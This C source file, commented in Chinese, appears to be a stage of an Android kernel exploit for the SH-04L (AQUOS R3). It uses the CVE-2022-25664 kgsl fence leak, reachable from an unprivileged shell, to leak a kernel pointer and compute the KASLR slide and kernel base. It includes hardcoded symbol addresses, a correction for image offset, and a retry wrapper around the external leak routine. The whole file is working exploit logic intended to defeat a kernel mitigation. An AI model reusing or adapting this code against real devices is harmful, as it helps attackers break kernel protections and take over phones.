/*
 * slide_kgsl.c —— 用 CVE-2022-25664 (kgsl fence leak) 求 KASLR slide
 *
 * 替代 Star-sh04l 里 perf 侧信道那条路（perf_fit_slide）。
 * 优点：确定性高、无采样噪声、单次成功即得精确值。
 *
 * 已验证环境：
 *   SH-04L (AQUOS R3 docomo) / 4.14.190-perf #5 / Apr 26 2021 / Android 11
 *   跨两次开机的实测残差恒为 0x1ff800，加 0x800 后精确 2MB 对齐。
 *
 * 依赖：/dev/kgsl-3d0 (0666, shell 可开)，无需 root。
 */

#ifndef SLIDE_KGSL_C
#define SLIDE_KGSL_C

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* ---------------- 目标常量（808SH 镜像 kallsyms 导出） ---------------- */

#define KGSL_TEXT_BASE              0xffffff8008080000ULL  /* _text, 未加 slide */
#define KGSL_SYNCSOURCE_FENCE_OPS   0xffffff80097aa298ULL  /* 泄漏锚点 */
#define KGSL_SYNC_FENCE_OPS         0xffffff80097aa250ULL  /* 第二锚点，差值 0x48 */

/*
 * SH-04L 与 808SH 的符号表固定偏差。
 *
 * 依据（见 LEAK-RESULT.md 第 9 节）：
 *   boot1 leaked=ffffff981dda9a98 → raw=18145ff800 → +800 = 1814600000 (2MB 对齐)
 *   boot2 leaked=ffffff80845a9a98 → raw=07adff800  → +800 = 07ae0000   (2MB 对齐)
 *   两次残差(raw % 2MB)均为 0x1ff800，完全一致。
 *
 * 物理含义：808SH(2021-03-17) 与 SH-04L(2021-04-26) 两次构建之间，
 * .text 之前的镜像头/对齐填充少了 0x800 字节，符号表整体前移。
 */
#define SH04L_IMAGE_DELTA           (-0x800LL)

/* KASLR 粒度（arm64, CONFIG_ARM64_VA_BITS=39） */
#define KASLR_ALIGN                 0x200000ULL

/* ---------------- 结果 ---------------- */

struct kgsl_leak_result {
  uint64_t ops;         /* 泄漏到的 kgsl_syncsource_fence_ops 运行时地址 */
  uint64_t object;      /* 泄漏到的 dma_fence 对象地址（堆，非镜像） */
  uint64_t raw_delta;   /* ops - KGSL_SYNCSOURCE_FENCE_OPS */
  uint64_t slide;       /* 修正后的 KASLR slide */
  uint64_t kbase;       /* 内核镜像运行时基址（= _text + slide） */
  int      align_ok;    /* slide 是否 2MB 对齐 */
};

/*
 * 把 808SH 的镜像偏移换成 SH-04L 运行时地址。
 *   off_808sh：nm kernel.elf 得到的符号值 - 0xffffff8008080000
 *   slide    ：kgsl_slide_from_ops 的结果
 */
static inline uint64_t sh04l_sym(uint64_t off_808sh, uint64_t slide) {
  return KGSL_TEXT_BASE + (uint64_t)((int64_t)off_808sh + SH04L_IMAGE_DELTA) +
         slide;
}

/*
 * 由泄漏值求 slide。
 * 返回 0 成功，-1 表示泄漏值明显无效（未对齐且无法修正）。
 */
static inline int kgsl_slide_from_ops(uint64_t leaked_ops,
                                      struct kgsl_leak_result *out) {
  if (!leaked_ops || leaked_ops < KGSL_TEXT_BASE) {
    return -1;
  }
  uint64_t raw = leaked_ops - KGSL_SYNCSOURCE_FENCE_OPS;
  uint64_t slide = raw - SH04L_IMAGE_DELTA; /* raw + 0x800 */

  out->ops = leaked_ops;
  out->raw_delta = raw;
  out->slide = slide;
  out->kbase = KGSL_TEXT_BASE + slide;
  out->align_ok = ((slide % KASLR_ALIGN) == 0);

  /*
   * 自检：用修正后的符号位置反算，必须精确等于泄漏值。
   *   注意 delta 必须参与 —— 符号表整体前移 0x800，
   *   参与加 slide 的是「SH-04L 的偏移」而不是「808SH 的偏移」。
   */
  if (sh04l_sym(KGSL_SYNCSOURCE_FENCE_OPS - KGSL_TEXT_BASE, slide) !=
      leaked_ops) {
    return -1;
  }
  return 0;
}

/* ---------------- 符号地址换算 ---------------- */

/* sh04l_sym() 已在前面定义，供自检与外部调用共用。 */

/* ====================================================================
 * 以下为外部实现（由 adreno_kernel.c / kgsl_utils.c 提供）
 * 这里只声明，避免把整个 kgsl 依赖拖进来。
 * ==================================================================== */

/* 触发一次泄漏。成功返回 1，并把 ops / object 写入 out。 */
extern int kgsl_leak_once(uint64_t *out_ops, uint64_t *out_object);

/*
 * 高层封装：最多尝试 max_tries 次，拿到 slide。
 * 返回 0 成功；-1 全部失败。
 */
static inline int kgsl_fit_slide(int max_tries, struct kgsl_leak_result *out) {
  for (int i = 0; i < max_tries; i++) {
    uint64_t ops = 0, obj = 0;
    if (!kgsl_leak_once(&ops, &obj)) {
      continue;
    }
    struct kgsl_leak_result r;
    memset(&r, 0, sizeof(r));
    if (kgsl_slide_from_ops(ops, &r) != 0) {
      printf("[kgsl] leaked ops %016llx looks invalid, retry\n",
             (unsigned long long)ops);
      continue;
    }
    r.object = obj;
    if (!r.align_ok) {
      printf("[kgsl] WARN slide %#llx not 2MB aligned — delta may have changed\n",
             (unsigned long long)r.slide);
      return -1;
    }
    printf("[kgsl] leak ok after %d tries\n", i + 1);
    printf("[kgsl]   ops    = %016llx\n", (unsigned long long)r.ops);
    printf("[kgsl]   object = %016llx\n", (unsigned long long)r.object);
    printf("[kgsl]   slide  = %#llx  kbase = %016llx\n",
           (unsigned long long)r.slide, (unsigned long long)r.kbase);
    /* 第二锚点自检：kgsl_sync_fence_ops 应比泄漏点低 0x48 */
    printf("[kgsl]   kgsl_sync_fence_ops = %016llx (expect ops-0x48)\n",
           (unsigned long long)(KGSL_SYNC_FENCE_OPS + r.slide));
    *out = r;
    return 0;
  }
  return -1;
}

#endif /* SLIDE_KGSL_C */
